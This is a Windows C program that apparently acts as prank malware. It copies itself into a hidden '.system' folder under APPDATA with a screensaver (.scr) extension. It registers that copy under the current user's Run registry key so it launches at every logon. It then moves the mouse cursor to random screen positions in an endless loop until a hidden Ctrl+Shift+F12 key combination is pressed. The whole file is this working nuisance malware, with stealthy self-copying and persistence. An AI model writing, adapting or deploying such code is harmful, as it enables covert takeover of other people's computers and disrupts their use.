#include <time.h>
#include <windows.h>
#include <stdio.h>

void create_folder(const char const *name, const char const *appdata_path, char *out_path) {
    const char *HIDDEN_FOLDER_NAME = ".system";

    char hidden_folder_path[MAX_PATH];

    snprintf(hidden_folder_path, MAX_PATH, "%s\\%s", appdata_path, HIDDEN_FOLDER_NAME);

    int success = CreateDirectory(hidden_folder_path, NULL);
    if (!success) {
        DWORD error = GetLastError();

        if (error != ERROR_ALREADY_EXISTS) {
            out_path = NULL;
            return;
        }
    }

    SetFileAttributes(hidden_folder_path, FILE_ATTRIBUTE_HIDDEN);

    snprintf(out_path, MAX_PATH, "%s\\%s", hidden_folder_path, name);

    success = CreateDirectory(out_path, NULL);
    if (!success) {
        DWORD error = GetLastError();

        if (error != ERROR_ALREADY_EXISTS) {
            out_path = NULL;
            return;
        }
    }
}

void clone_executable_to_folder(const char const *name, const char const *path_copy_from, const char const *path_copy_to, char *out_executable_copy_path) {
    if (path_copy_to == NULL) {
        return;
    }

    snprintf(out_executable_copy_path, MAX_PATH, "%s\\%s.scr", path_copy_to, name);

    int success = CopyFile(path_copy_from, out_executable_copy_path, FALSE);
    if (!success) {
        DWORD error = GetLastError();

        if (error != ERROR_ALREADY_EXISTS) {
            out_executable_copy_path = NULL;
        }
    }
}

void create_startup_registry(const char const *name, const char const *registry_data, const size_t length) {
    if ((registry_data == NULL) || (length == 0)) {
        return;
    }

    HKEY hKey;
    LONG result;
    DWORD diposition;

    const char *REGISTRY_PATH = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";

    result = RegCreateKeyEx(
        HKEY_CURRENT_USER,
        REGISTRY_PATH,
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        &diposition);

    if (result != ERROR_SUCCESS) {
        return;
    }

    RegSetValueEx(
        hKey,
        name,
        0,
        REG_SZ,
        (const BYTE*)registry_data,
        length + 1);
}

void start_infinite_cursor_loop() {
    srand(time(NULL));

    const short PRESSED = 0x8000;
    const int MIN = 0;

    int max_width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int max_height = GetSystemMetrics(SM_CYVIRTUALSCREEN);

    int randomize_cursor_position = 1;

    for (;;) {
        short is_ctrl_pressed = (GetAsyncKeyState(VK_CONTROL) & PRESSED);
        short is_shift_pressed = (GetAsyncKeyState(VK_SHIFT) & PRESSED);

        short is_f1_pressed = (GetAsyncKeyState(VK_F1) & PRESSED);
        int pause = (is_ctrl_pressed && is_shift_pressed && is_f1_pressed);
        if (pause) {
            randomize_cursor_position = 0;
            continue;
        }

        short is_f2_pressed = (GetAsyncKeyState(VK_F2) & PRESSED);
        int play = (is_ctrl_pressed && is_shift_pressed && is_f2_pressed);
        if (play) {
            randomize_cursor_position = 1;
            continue;
        }

        short is_f12_pressed = (GetAsyncKeyState(VK_F12) & PRESSED);
        int kill = (is_ctrl_pressed && is_shift_pressed && is_f12_pressed);
        if (kill) {
            break;
        }

        if (randomize_cursor_position) {
            int width = (MIN + (rand() % (max_width - MIN + 1)));
            int height = (MIN + (rand() % (max_height - MIN + 1)));

            SetCursorPos(width, height);
        }
    }
}

int main() {
    const char *NAME = "Cursor";

    char *appdata_path = getenv("APPDATA");

    char current_executable_path[MAX_PATH];
    GetModuleFileName(NULL, current_executable_path, MAX_PATH);

    int is_already_in_appdata = strncmp(current_executable_path, appdata_path, strlen(appdata_path)) == 0;
    if (!is_already_in_appdata) {
        char executable_copy_folder_path[MAX_PATH];
        char executable_copy_path[MAX_PATH];

        create_folder(NAME, appdata_path, executable_copy_folder_path);
        clone_executable_to_folder(NAME, current_executable_path, executable_copy_folder_path, executable_copy_path);
        create_startup_registry(NAME, executable_copy_path, strlen(executable_copy_path));
    }

    start_infinite_cursor_loop();

    return 0;
}
